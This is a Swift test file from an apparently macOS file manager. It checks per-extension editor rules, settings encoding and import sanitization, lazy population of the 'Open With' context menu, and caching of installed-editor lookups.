    func externalEditorResolverMultiFileGrouping() {
        let cursorPath = "/Applications/Cursor.app"
        let previewPath = "/System/Applications/Preview.app"
        let customDefaultPath = "/Applications/Nova.app"
        let installedApps: Set<String> = [cursorPath, previewPath, customDefaultPath]

        let rules = [
            FileTypeEditorRule(extensions: ["ts", "swift"], applicationPath: cursorPath, isEnabled: true),
            FileTypeEditorRule(extensions: ["svg", "png"], applicationPath: previewPath, isEnabled: true),
        ]

        let htmlURL = URL(fileURLWithPath: "/tmp/index.html")
        let tsURL = URL(fileURLWithPath: "/tmp/app.ts")
        let svgURL = URL(fileURLWithPath: "/tmp/logo.svg")
        let swiftURL = URL(fileURLWithPath: "/tmp/main.swift")
        let dirURL = URL(fileURLWithPath: "/tmp/project.ts", isDirectory: true)

        let grouped = ExternalEditorResolver.groupFilesByEditor(
            urls: [htmlURL, tsURL, svgURL, swiftURL, dirURL],
            rules: rules,
            customEditorApp: customDefaultPath,
            defaultEditorPathProvider: { "/System/Applications/TextEdit.app" },
            fileExists: { installedApps.contains($0) }
        )

        #expect(grouped.missingRuleAppPaths.isEmpty)
        #expect(grouped.batches.count == 3)
        #expect(grouped.batches[0].applicationURL.path == customDefaultPath)
        #expect(grouped.batches[0].fileURLs == [htmlURL, dirURL])
        #expect(grouped.batches[1].applicationURL.path == cursorPath)
        #expect(grouped.batches[1].fileURLs == [tsURL, swiftURL])
        #expect(grouped.batches[2].applicationURL.path == previewPath)
        #expect(grouped.batches[2].fileURLs == [svgURL])
    }

    @Test("UserSettings fileTypeEditorRules Codable round-trip, backward compatibility, upsert, and import sanitization")
    func fileTypeEditorRulesCodableUpsertAndSanitization() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        // 1. Backward-compatible decoding when fileTypeEditorRules is missing
        let legacyJSON = Data("{\"customEditorApp\":\"/System/Applications/TextEdit.app\"}".utf8)
        let decodedLegacy = try JSONDecoder().decode(UserSettings.self, from: legacyJSON)
        #expect(decodedLegacy.customEditorApp == "/System/Applications/TextEdit.app")
        #expect(decodedLegacy.fileTypeEditorRules.isEmpty)

        // 2. Round-trip with rules
        var settings = UserSettings()
        let mdRule = FileTypeEditorRule(extensions: [".MD", "markdown"], applicationPath: "/Applications/Nova.app", isEnabled: true)
        let sqlRule = FileTypeEditorRule(extensions: ["sql"], applicationPath: "/Applications/TablePlus.app", isEnabled: false)
        settings.fileTypeEditorRules = [mdRule, sqlRule]

        let encoded = try JSONEncoder().encode(settings)
        let roundTripped = try JSONDecoder().decode(UserSettings.self, from: encoded)
        #expect(roundTripped.fileTypeEditorRules == [mdRule, sqlRule])

        // 3. Upsert updates existing single-extension rule and removes shadowed extension from multi-extension rules
        var pinned = settings
        let updatedSQL = pinned.upsertFileTypeEditorRule(forExtension: ".SQL", applicationPath: "/Applications/DataGrip.app")
        #expect(updatedSQL?.id == sqlRule.id)
        #expect(updatedSQL?.isEnabled == true)
        #expect(updatedSQL?.applicationPath == "/Applications/DataGrip.app")
        #expect(pinned.fileTypeEditorRules.count == 2)

        let pinnedMD = pinned.upsertFileTypeEditorRule(forExtension: "md", applicationPath: "/Applications/Cursor.app")
        #expect(pinnedMD?.extensions == ["md"])
        #expect(pinnedMD?.applicationPath == "/Applications/Cursor.app")
        #expect(pinned.fileTypeEditorRules.first(where: { $0.id == mdRule.id })?.extensions == ["markdown"])

        // 4. Import sanitization strips fileTypeEditorRules and reports localized count
        let exportURL = dir.appendingPathComponent("editor-rules-import.json")
        if case .failure(let err) = SettingsStore.exportJSON(settings, to: exportURL) {
            Issue.record("exportJSON failed: \(err.message)")
            return
        }
        guard case .success(let report) = SettingsStore.importJSONWithReport(from: exportURL) else {
            Issue.record("importJSONWithReport failed")
            return
        }
        #expect(report.settings.fileTypeEditorRules.isEmpty)
        let expectedDescription = String(
            format: GotooL10n.text(
                "settings.import.stripped.fileTypeEditorRules",
                defaultValue: "Per-extension editor rules (%d)"
            ),
            2
        )
        #expect(report.strippedFields.contains(expectedDescription))
    }

    @MainActor
    @Test("FileContextMenu Open With submenu exposes per-extension editor pinning action")
    func fileContextMenuOpenWithExtensionPinning() throws {
        let menuBuilder = FileContextMenu()
        var pinnedEvents: [(appURL: URL, ext: String)] = []
        var pinnedOtherExts: [String] = []
        menuBuilder.onAction = { action in
            switch action {
            case .pinEditorAppForExtension(let appURL, let ext):
                pinnedEvents.append((appURL, ext))
            case .pinOtherEditorAppForExtension(let ext):
                pinnedOtherExts.append(ext)
            default:
                break
            }
        }

        let openWithTitle = GotooL10n.text("contextMenu.openWith", defaultValue: "Open With")
        let expectedPinTitle = String(
            format: GotooL10n.text(
                "contextMenu.alwaysOpenExtensionInEditorWith",
                defaultValue: "Always Open \".%@\" in Editor With"
            ),
            "sql"
        )
        let otherTitle = GotooL10n.text("contextMenu.otherAppEllipsis", defaultValue: "Other…")

        let serverID = UUID()
        let remoteDir = RemoteLocationURL.make(serverID: serverID, remotePath: "/db")
        let sqlFile = FileEntry(
            url: RemoteLocationURL.make(serverID: serverID, remotePath: "/db/schema.sql"),
            name: "schema.sql",
            isDirectory: false,
            isRemote: true
        )
        let menu = menuBuilder.buildMenu(
            for: [sqlFile],
            directory: remoteDir,
            hasClipboard: false,
            hasOtherPane: false,
            isRemoteDirectory: true
        )
        let openWithItem = try #require(menu.items.first(where: { $0.title == openWithTitle }))
        let openWithSub = try #require(openWithItem.submenu)
        openWithSub.delegate?.menuNeedsUpdate?(openWithSub)
        let pinItem = try #require(openWithSub.items.first(where: { $0.title == expectedPinTitle }))
        let pinSub = try #require(pinItem.submenu)
        pinSub.delegate?.menuNeedsUpdate?(pinSub)

        let firstAppItem = try #require(pinSub.items.first(where: { !$0.isSeparatorItem && $0.title != otherTitle }))
        let appAction = try #require(firstAppItem.action)
        _ = menuBuilder.perform(appAction, with: firstAppItem)
        #expect(pinnedEvents.count == 1)
        #expect(pinnedEvents.first?.ext == "sql")

        let pinOtherItem = try #require(pinSub.items.first(where: { $0.title == otherTitle }))
        let otherAction = try #require(pinOtherItem.action)
        _ = menuBuilder.perform(otherAction, with: pinOtherItem)
        #expect(pinnedOtherExts == ["sql"])

        // Mixed extensions should omit the single-extension pinning submenu
        let mdFile = FileEntry(
            url: RemoteLocationURL.make(serverID: serverID, remotePath: "/db/readme.md"),
            name: "readme.md",
            isDirectory: false,
            isRemote: true
        )
        let mixedMenu = menuBuilder.buildMenu(
            for: [sqlFile, mdFile],
            directory: remoteDir,
            hasClipboard: false,
            hasOtherPane: false,
            isRemoteDirectory: true
        )
        let mixedOpenWithSub = try #require(mixedMenu.items.first(where: { $0.title == openWithTitle })?.submenu)
        mixedOpenWithSub.delegate?.menuNeedsUpdate?(mixedOpenWithSub)
        let hasPinTitle = mixedOpenWithSub.items.contains(where: { $0.title == expectedPinTitle })
        #expect(hasPinTitle == false)
    }

    @MainActor
    @Test("FileContextMenu defers Open With and editor pinning population until menuNeedsUpdate across local, remote, and cloud selections")
    func fileContextMenuLazyOpenWithSubmenuDefersWorkUntilMenuNeedsUpdate() throws {
        let dir = try makeTempDir()
        defer { try? FileManager.default.removeItem(at: dir) }

        let swiftFileURL = dir.appendingPathComponent("sample.swift")
        try Data("let x = 1\n".utf8).write(to: swiftFileURL)
        let localEntry = FileService.makeEntry(for: swiftFileURL)

        let openWithTitle = GotooL10n.text("contextMenu.openWith", defaultValue: "Open With")
        let otherTitle = GotooL10n.text("contextMenu.otherAppEllipsis", defaultValue: "Other…")
        let expectedPinTitle = String(
            format: GotooL10n.text(
                "contextMenu.alwaysOpenExtensionInEditorWith",
                defaultValue: "Always Open \".%@\" in Editor With"
            ),
            "swift"
        )

        let state = AppState.shared
        let origRules = state.settings.fileTypeEditorRules
        let textEditPath = "/System/Applications/TextEdit.app"
        defer {
            state.updateSettings { $0.fileTypeEditorRules = origRules }
            FileContextMenu.resetOpenWithCachesForTesting()
            QuickLaunchService.resetCaches()
        }
        state.updateSettings {
            $0.fileTypeEditorRules = [
                FileTypeEditorRule(extensions: ["swift"], applicationPath: textEditPath, isEnabled: true)
            ]
        }

        FileContextMenu.resetOpenWithCachesForTesting()
        QuickLaunchService.resetCaches()

        let menuBuilder = FileContextMenu()
        let built = menuBuilder.buildMenu(for: [localEntry], directory: dir, hasClipboard: false, hasOtherPane: false)

        // Transfer into a host NSMenu (matching FileListView/FileIconsView/FileColumnsView/FileGalleryView)
        let hostMenu = NSMenu()
        _ = FileContextMenu.transferItems(from: built, to: hostMenu)

        let openWithItem = try #require(hostMenu.items.first(where: { $0.title == openWithTitle }))
        let openWithSub = try #require(openWithItem.submenu)
        #expect(openWithSub.items.isEmpty)
        #expect(openWithSub.delegate != nil)
        #expect(QuickLaunchService.detectInstalledEditorsCallCountForTesting == 0)

        // Opening "Open With" populates recommended apps + Other… + nested lazy pinning item,
        // without eagerly populating the pinning submenu or calling detectInstalledEditors.
        openWithSub.delegate?.menuNeedsUpdate?(openWithSub)
        let openWithItemCount = openWithSub.items.count
        let hasOtherItem = openWithSub.items.contains(where: { $0.title == otherTitle })
        #expect(hasOtherItem)
        #expect(QuickLaunchService.detectInstalledEditorsCallCountForTesting == 0)

        let pinItem = try #require(openWithSub.items.first(where: { $0.title == expectedPinTitle }))
        let pinSub = try #require(pinItem.submenu)
        #expect(pinSub.items.isEmpty)
        #expect(pinSub.delegate != nil)

        // Repeated menuNeedsUpdate on Open With is idempotent
        openWithSub.delegate?.menuNeedsUpdate?(openWithSub)
        #expect(openWithSub.items.count == openWithItemCount)

        // Opening the pinning submenu populates candidates, sets .on for pinned editor, and includes Other…
        pinSub.delegate?.menuNeedsUpdate?(pinSub)
        let pinItemCount = pinSub.items.count
        #expect(QuickLaunchService.detectInstalledEditorsCallCountForTesting >= 1)
        let hasPinOther = pinSub.items.contains(where: { $0.title == otherTitle })
        #expect(hasPinOther)
        let hasCheckedPinnedEditor = pinSub.items.contains(where: { $0.state == .on })
        #expect(hasCheckedPinnedEditor)

        // Repeated menuNeedsUpdate on pinning submenu is idempotent
        pinSub.delegate?.menuNeedsUpdate?(pinSub)
        #expect(pinSub.items.count == pinItemCount)

        // Remote and cloud buildMenu calls also leave Open With empty and skip detectInstalledEditors
        QuickLaunchService.resetCaches()
        let serverID = UUID()
        let remoteDir = RemoteLocationURL.make(serverID: serverID, remotePath: "/srv")
        let remoteFile = FileEntry(
            url: RemoteLocationURL.make(serverID: serverID, remotePath: "/srv/app.log"),
            name: "app.log",
            isDirectory: false,
            isRemote: true
        )
        let remoteMenu = menuBuilder.buildMenu(
            for: [remoteFile],
            directory: remoteDir,
            hasClipboard: false,
            hasOtherPane: false,
            isRemoteDirectory: true
        )
        let remoteOpenWithSub = try #require(remoteMenu.items.first(where: { $0.title == openWithTitle })?.submenu)
        #expect(remoteOpenWithSub.items.isEmpty)
        #expect(QuickLaunchService.detectInstalledEditorsCallCountForTesting == 0)

        let accountID = UUID()
        let cloudDir = CloudLocationURL.make(provider: .googleDrive, accountID: accountID, remoteID: "root")
        let cloudFile = FileEntry(
            url: CloudLocationURL.make(provider: .googleDrive, accountID: accountID, remoteID: "f-1"),
            name: "notes.md",
            isDirectory: false,
            isRemote: true,
            remoteID: "f-1",
            cloudSyncState: .cloudOnly
        )
        let cloudMenu = menuBuilder.buildMenu(
            for: [cloudFile],
            directory: cloudDir,
            hasClipboard: false,
            hasOtherPane: false,
            isCloudDirectory: true
        )
        let cloudOpenWithSub = try #require(cloudMenu.items.first(where: { $0.title == openWithTitle })?.submenu)
        #expect(cloudOpenWithSub.items.isEmpty)
        #expect(QuickLaunchService.detectInstalledEditorsCallCountForTesting == 0)
    }

    @Test("QuickLaunchService caches installed editors and app display names within TTL and honors resetCaches")
    func quickLaunchServiceTTLCachesAndReset() throws {
        let dir = try makeTempDir()
        defer {
            QuickLaunchService.resetCaches()
            try? FileManager.default.removeItem(at: dir)
        }

        let customApp = dir.appendingPathComponent("CacheProbeEditor.app", isDirectory: true)
        let contentsDir = customApp.appendingPathComponent("Contents", isDirectory: true)
        try FileManager.default.createDirectory(at: contentsDir, withIntermediateDirectories: true)
        let infoPlistURL = contentsDir.appendingPathComponent("Info.plist")

        func writeDisplayName(_ name: String) throws {
            let plist: [String: Any] = [
                "CFBundleIdentifier": "com.gotoo.test.cacheprobe",
                "CFBundleDisplayName": name,
                "CFBundleName": name,
            ]
            let data = try PropertyListSerialization.data(fromPropertyList: plist, format: .xml, options: 0)
            try data.write(to: infoPlistURL)
        }

        try writeDisplayName("CacheProbeAlpha")
        QuickLaunchService.resetCaches()

        // 1. displayNameForApp caches result within TTL without re-reading Info.plist
        let firstDisplayName = QuickLaunchService.displayNameForApp(at: customApp.path)
        #expect(firstDisplayName == "CacheProbeAlpha")
        #expect(QuickLaunchService.displayNameCacheMissCountForTesting == 1)

        try writeDisplayName("CacheProbeBeta")
        let cachedDisplayName = QuickLaunchService.displayNameForApp(at: customApp.path)
        #expect(cachedDisplayName == "CacheProbeAlpha")
        #expect(QuickLaunchService.displayNameCacheMissCountForTesting == 1)

        // 2. detectInstalledEditors caches result within TTL without re-running fileExists
        let firstEditors = QuickLaunchService.detectInstalledEditors(including: customApp.path)
        let firstHasCustom = firstEditors.contains(where: { $0.path == customApp.path && $0.name.contains("(自定义)") })
        #expect(firstHasCustom)
        #expect(QuickLaunchService.detectInstalledEditorsCacheMissCountForTesting == 1)

        try FileManager.default.removeItem(at: customApp)
        let cachedEditors = QuickLaunchService.detectInstalledEditors(including: customApp.path)
        let cachedHasCustom = cachedEditors.contains(where: { $0.path == customApp.path && $0.name.contains("(自定义)") })
        #expect(cachedHasCustom)
        #expect(QuickLaunchService.detectInstalledEditorsCacheMissCountForTesting == 1)

        // 3. resetCaches invalidates both caches
        QuickLaunchService.resetCaches()
        let refreshedEditors = QuickLaunchService.detectInstalledEditors(including: customApp.path)
        let refreshedHasCustom = refreshedEditors.contains(where: { $0.path == customApp.path })
        #expect(refreshedHasCustom == false)
        #expect(QuickLaunchService.detectInstalledEditorsCacheMissCountForTesting == 1)

        try FileManager.default.createDirectory(at: contentsDir, withIntermediateDirectories: true)
        try writeDisplayName("CacheProbeBeta")
        let refreshedDisplayName = QuickLaunchService.displayNameForApp(at: customApp.path)
        #expect(refreshedDisplayName == "CacheProbeBeta")
        #expect(QuickLaunchService.displayNameCacheMissCountForTesting == 1)

        // 4. Fallback order: CFBundleName when CFBundleDisplayName is blank/absent, then filename without .app
        QuickLaunchService.resetCaches()
        let fallbackNamePlist: [String: Any] = [
            "CFBundleIdentifier": "com.gotoo.test.cacheprobe",
            "CFBundleDisplayName": "   ",
            "CFBundleName": "CacheProbeFallbackName",
        ]
        let fallbackNameData = try PropertyListSerialization.data(fromPropertyList: fallbackNamePlist, format: .xml, options: 0)
        try fallbackNameData.write(to: infoPlistURL)
        #expect(QuickLaunchService.displayNameForApp(at: customApp.path) == "CacheProbeFallbackName")

        QuickLaunchService.resetCaches()
        try FileManager.default.removeItem(at: infoPlistURL)
        #expect(QuickLaunchService.displayNameForApp(at: customApp.path) == "CacheProbeEditor")
    }

    @MainActor
    @Test("FileContextMenu buildMenu cold-cache micro-benchmark stays fast across 50 mixed-extension iterations")
    func fileContextMenuBuildMenuLazyOpenWithBenchmark() throws {
        let dir = try makeTempDir()
        defer {
            FileContextMenu.resetOpenWithCachesForTesting()
            QuickLaunchService.resetCaches()
            try? FileManager.default.removeItem(at: dir)
        }

        let filenames = ["a.txt", "b.swift", "c.json", "d.md", "e.png"]
        var entries: [FileEntry] = []
        for name in filenames {
            let url = dir.appendingPathComponent(name)
            try Data("payload".utf8).write(to: url)
            entries.append(FileService.makeEntry(for: url))
        }

        let openWithTitle = GotooL10n.text("contextMenu.openWith", defaultValue: "Open With")
        let menuBuilder = FileContextMenu()
        let clock = ContinuousClock()
        var totalDuration: Duration = .zero

        for _ in 0..<50 {
            FileContextMenu.resetOpenWithCachesForTesting()
            QuickLaunchService.resetCaches()
            let start = clock.now
            let menu = menuBuilder.buildMenu(for: entries, directory: dir, hasClipboard: false, hasOtherPane: false)
            totalDuration += start.duration(to: clock.now)

            let openWithSub = try #require(menu.items.first(where: { $0.title == openWithTitle })?.submenu)
            #expect(openWithSub.items.isEmpty)
            #expect(QuickLaunchService.detectInstalledEditorsCallCountForTesting == 0)
        }

        #expect(totalDuration < .seconds(5))
    }
}
